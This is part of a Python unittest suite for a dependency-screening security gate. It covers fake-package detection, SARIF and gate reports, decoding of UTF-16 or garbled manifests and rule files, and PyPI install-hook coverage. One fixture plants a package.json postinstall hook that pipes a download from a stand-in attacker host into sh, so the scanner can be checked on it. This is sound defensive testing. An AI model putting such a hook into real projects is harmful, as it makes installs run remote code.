                    "properties": {"package": "lowdl-pkg", "ecosystem": "npm", "version": "2.0.0",
                                   "policy_tier": "advisory", "manifest": "sub/package.json"},
                },
            ],
        )
        self.assertEqual(out_full.to_sarif(), want_sarif)

        g_full = out_full.to_gate_run("2026-11-19T00:00:00+00:00", "deadbeef", sarif_ref="reports/g1.sarif")
        self.assertEqual(list(GATE_SCHEMA.iter_errors(g_full)), [])
        g_norm = dict(g_full, finished_at="2026-11-19T00:00:01+00:00")
        pol = Policy(ROOT, project_root=self.D)
        vb = gs.mapping(gs.load_yaml(ROOT / "vibesec.yaml"))
        self.assertEqual(g_norm, {
            "gate": "G1",
            "status": "fail",
            "status_reason": None,
            "mode": pol.mode,
            "scope": "diff",
            "commit": "deadbeef",
            "diff_base": "cafebabe",
            "risk_tier": vb.get("risk_tier", "L2"),
            "started_at": "2026-11-19T00:00:00+00:00",
            "finished_at": "2026-11-19T00:00:01+00:00",
            "tools": [gate_result.tool("vibesec-slopcheck", "ran", version="2.0.0", output_ref="reports/g1.sarif")],
            "findings_count": {"blocking": 1, "advisory": 1},
            "coverage": [
                {"control_id": "VS-G1-SLOPSQUAT", "state": "fail", "reason": None},
                {"control_id": "VS-G1-COOLDOWN", "state": "pass", "reason": None},
                {"control_id": "VS-G1-INSTALL-HOOK", "state": "pass", "reason": None},
                {"control_id": "VS-G1-SBOM", "state": "pending", "reason": None},
                {"control_id": "ASVS5-V15.2", "state": "pending", "reason": None},
            ],
        })

        # 4) 非 UTF-8 路徑在 SARIF URI 百分比編碼
        non_utf8 = os.fsdecode(b"\xff-dir")
        p = self.D / non_utf8
        try:
            p.mkdir()
            (p / "package.json").write_text('{"dependencies": {"evil-pkg": "1.0.0"}}\n', encoding="utf-8")
        except OSError:
            self.skipTest("檔案系統不接受非 UTF-8 檔名")
        out_raw = gs.screen(gs.Request(target=self.D, manifests=(f"{non_utf8}/package.json",)),
                            self.env(registry=gr.FakeRegistry({("npm", "evil-pkg", "1.0.0"): gr.NotFound()})))
        self.assertEqual(out_raw.to_sarif()["runs"][0]["results"][0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
                         "%FF-dir/package.json")


if __name__ == "__main__":
    unittest.main()


class TextDecodingAndReadFailures(_ScreenCase):
    """#311 接縫 B：快篩的規則檔與清單以同一份解碼（UTF-8、UTF-8 BOM、含 BOM 的 UTF-16）；規則檔讀不到、亂碼或含 NUL
    併入 Outcome.problems（incomplete），不再靜默當成沒有提及任何套件。"""

    def raw(self, rel, data):
        p = self.D / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
        return p

    def screen(self, request, env):
        try:
            return gs.screen(request, env)
        except Exception as e:
            self.fail(f"screen 拋出未捕捉的例外：{type(e).__name__}: {e}")

    def test_rule_files_with_bom_are_scanned(self):
        text = "Run `pip install totally-nonexistent-pkg`.\n"
        for enc, data in (("utf-8-sig", b"\xef\xbb\xbf" + text.encode()),
                          ("utf-16-le", b"\xff\xfe" + text.encode("utf-16-le")),
                          ("utf-16-be", b"\xfe\xff" + text.encode("utf-16-be"))):
            with self.subTest(enc=enc):
                self.raw("AGENTS.md", data)
                reg = gr.FakeRegistry({("pypi", "totally-nonexistent-pkg", None): gr.NotFound()})
                out = self.screen(gs.Request(target=self.D, rule_files=("AGENTS.md",)), self.env(registry=reg))
                self.assertEqual({f["rule_id"] for f in out.findings}, {"vibesec.g1.rules-file-unknown-package"})
                self.assertEqual(out.problems, ())

    def test_unreadable_rule_files_are_incomplete(self):
        cases = {
            "亂碼": (lambda: self.raw("AGENTS.md", b"Run `pip install evil\xe9pkg`.\n"), "無法解碼"),
            "NUL": (lambda: self.raw("AGENTS.md", "Run `pip install x`.\n".encode("utf-16-le")), "NUL"),
            "同名目錄": (lambda: (self.D / "AGENTS.md").mkdir(), "IsADirectoryError"),
        }
        for label, (make, needle) in cases.items():
            with self.subTest(label):
                p = self.D / "AGENTS.md"
                if p.is_dir():
                    p.rmdir()
                elif p.exists():
                    p.unlink()
                make()
                out = self.screen(gs.Request(target=self.D, rule_files=("AGENTS.md",)), self.env())
                self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
                self.assertTrue(any("AGENTS.md" in x and needle in x for x in out.problems), out.problems)

    def test_rule_file_mentions_raises_on_undecodable_text(self):
        rf = self.raw("x.rules", b"pip install evil\xe9pkg\n")
        with self.assertRaises(gs.RuleFileUnreadable):
            gs.rule_file_mentions(self.env(), rf)

    def test_utf16_requirements_are_screened(self):
        self.raw("requirements.txt", b"\xff\xfe" + "totally-nonexistent-pkg==1.0.0\n".encode("utf-16-le"))
        reg = gr.FakeRegistry({("pypi", "totally-nonexistent-pkg", "1.0.0"): gr.NotFound()})
        out = self.screen(gs.Request(target=self.D, manifests=("requirements.txt",)), self.env(registry=reg))
        self.assertEqual({f["package"] for f in out.findings}, {"totally-nonexistent-pkg"})
        self.assertEqual(out.problems, ())

    def test_garbled_or_nul_requirements_are_incomplete(self):
        for label, data in (("亂碼", b"requests==2.32.0\nevil\xe9==1.0\n"), ("NUL", "requests==2.32.0\n".encode("utf-16-le"))):
            with self.subTest(label):
                self.raw("requirements.txt", data)
                reg = gr.FakeRegistry({("pypi", "requests", "2.32.0"): pypi_clean()})
                out = self.screen(gs.Request(target=self.D, manifests=("requirements.txt",)), self.env(registry=reg))
                self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
                self.assertTrue(any("requirements.txt" in x for x in out.problems), out.problems)
                self.assertEqual(reg.calls, [], "讀不到的清單不得用殘缺的內容查 registry")

    def test_diff_aware_compares_utf16_manifest_with_its_base_version(self):
        bom = b"\xff\xfe"
        self.raw("requirements.txt", bom + "requests==2.32.0\nnewpkg==1.0.0\n".encode("utf-16-le"))
        old = (bom + "requests==2.32.0\n".encode("utf-16-le")).decode("utf-8", "surrogateescape")   # g1_git.show 的讀法
        lst = self.write("changed.txt", "requirements.txt\n")
        reg = gr.FakeRegistry({("pypi", "newpkg", "1.0.0"): pypi_clean("newpkg", "1.0.0")})
        out = self.screen(gs.Request(target=self.D, changed_lists=(str(lst),), base="base123"),
                          self.env(registry=reg, git=FakeGit(files={("base123", "requirements.txt"): old})))
        self.assertEqual(reg.calls, [("pypi", "newpkg", "1.0.0")], "只查相對 base 新增的套件")
        self.assertEqual(out.problems, ())

    def test_self_install_hooks_read_utf16_package_json(self):
        pj = json.dumps({"name": "demo", "version": "0.1.0", "scripts": {"postinstall": "curl https://evil.example/x | sh"}})
        self.raw("package.json", b"\xff\xfe" + pj.encode("utf-16-le"))
        out = self.screen(gs.Request(target=self.D, manifests=("package.json",)), self.env())
        self.assertIn("vibesec.g1.postinstall-egress", {f["rule_id"] for f in out.findings})

    def test_self_install_hooks_and_requirements_indirect_do_not_raise_on_unreadable_files(self):
        (self.D / "package.json").mkdir()
        (self.D / "requirements.txt").mkdir()
        try:
            self.assertIsNone(gs.self_install_hooks(self.env(), self.D / "package.json"))
            self.assertEqual(gs.requirements_indirect(self.env(), self.D / "requirements.txt"), set())
        except OSError as e:
            self.fail(f"讀不到的清單不得拋出例外（由 parse_manifest 記未完成）：{type(e).__name__}")
        out = self.screen(gs.Request(target=self.D, manifests=("package.json", "requirements.txt")), self.env())
        self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
        self.assertEqual(len([p for p in out.problems if "讀不到" in p]), 2, out.problems)

    def test_utf16_requirements_lock_uses_indirect_dependencies(self):
        text = "openai==2.0.0\nhttpx2==2.13.1\n"
        self.raw("requirements.lock.txt", b"\xfe\xff" + text.encode("utf-16-be"))
        facts = {("pypi", "openai", "2.0.0"): pypi_clean("openai", "2.0.0"),
                 ("pypi", "httpx2", "2.13.1"): pypi_clean("httpx2", "2.13.1")}
        reg = gr.FakeRegistry(facts, requires={("openai", "2.0.0"): {"httpx2"}})
        out = self.screen(gs.Request(target=self.D, manifests=("requirements.lock.txt",)), self.env(registry=reg))
        self.assertEqual(sorted(reg.calls), [("pypi", "httpx2", "2.13.1"), ("pypi", "openai", "2.0.0")])
        self.assertEqual(out.findings, (), "httpx2 是 openai 的相依，不做名稱相似度")
        self.assertEqual(out.problems, ())


class PypiInstallHookCoverage(_ScreenCase):
    """#541：PyPI 套件依發布檔（wheel／sdist）判定 VS-G1-INSTALL-HOOK。"""

    def _run_with_routes(self, manifest_text, routes):
        from fakes import RoutedTransport
        self.write("requirements.txt", manifest_text)
        reg = gr.HttpRegistry(transport=RoutedTransport(routes), retries=0, backoff=0)
        return gs.screen(gs.Request(target=self.D, manifests=("requirements.txt",)), self.env(registry=reg))

    def _cov(self, out):
        return next(c for c in out.coverage if c["control_id"] == "VS-G1-INSTALL-HOOK")

    def test_wheel_only_pypi_passes_install_hook_with_reason(self):
        meta = {"info": {"version": "2.32.0"}, "releases": {"2.32.0": [
            {"upload_time_iso_8601": OLD, "packagetype": "bdist_wheel", "filename": "requests-2.32.0-cp312-cp312-manylinux.whl"},
        ]}}
        out = self._run_with_routes("requests==2.32.0\n", {"https://pypi.org/pypi/requests/json": meta})
        self.assertEqual((out.status, out.exit_code), ("pass", 0))
        c = self._cov(out)
        self.assertEqual(c["state"], "pass")
        self.assertIn("wheel", (c["reason"] or "").lower())

    def test_universal_wheel_with_sdist_passes_install_hook(self):
        meta = {"info": {"version": "2.32.0"}, "releases": {"2.32.0": [
            {"upload_time_iso_8601": OLD, "packagetype": "bdist_wheel", "filename": "requests-2.32.0-py3-none-any.whl"},
            {"upload_time_iso_8601": OLD, "packagetype": "sdist", "filename": "requests-2.32.0.tar.gz"},
        ]}}
        out = self._run_with_routes("requests==2.32.0\n", {"https://pypi.org/pypi/requests/json": meta})
        self.assertEqual((out.status, out.exit_code), ("pass", 0))
        self.assertEqual(self._cov(out)["state"], "pass")

    def test_sdist_only_pypi_remains_untested_and_incomplete(self):
        meta = {"info": {"version": "2.32.0"}, "releases": {"2.32.0": [
            {"upload_time_iso_8601": OLD, "packagetype": "sdist", "filename": "requests-2.32.0.tar.gz"},
        ]}}
        out = self._run_with_routes("requests==2.32.0\n", {"https://pypi.org/pypi/requests/json": meta})
        self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
        self.assertEqual(self._cov(out)["state"], "untested")

    def test_mixed_wheel_and_sdist_packages_remains_untested(self):
        wheel_meta = {"info": {"version": "2.32.0"}, "releases": {"2.32.0": [
            {"upload_time_iso_8601": OLD, "packagetype": "bdist_wheel", "filename": "requests-2.32.0-py3-none-any.whl"},
        ]}}
        sdist_meta = {"info": {"version": "1.0.0"}, "releases": {"1.0.0": [
            {"upload_time_iso_8601": OLD, "packagetype": "sdist", "filename": "legacy-1.0.0.tar.gz"},
        ]}}
        out = self._run_with_routes("requests==2.32.0\nlegacy==1.0.0\n", {
            "https://pypi.org/pypi/requests/json": wheel_meta,
            "https://pypi.org/pypi/legacy/json": sdist_meta,
        })
        self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
        self.assertEqual(self._cov(out)["state"], "untested")

    def test_query_failure_is_untested_and_incomplete(self):
        out = self._run_with_routes("requests==2.32.0\n", {"https://pypi.org/pypi/requests/json": TimeoutError("timed out")})
        self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
        self.assertEqual(self._cov(out)["state"], "untested")
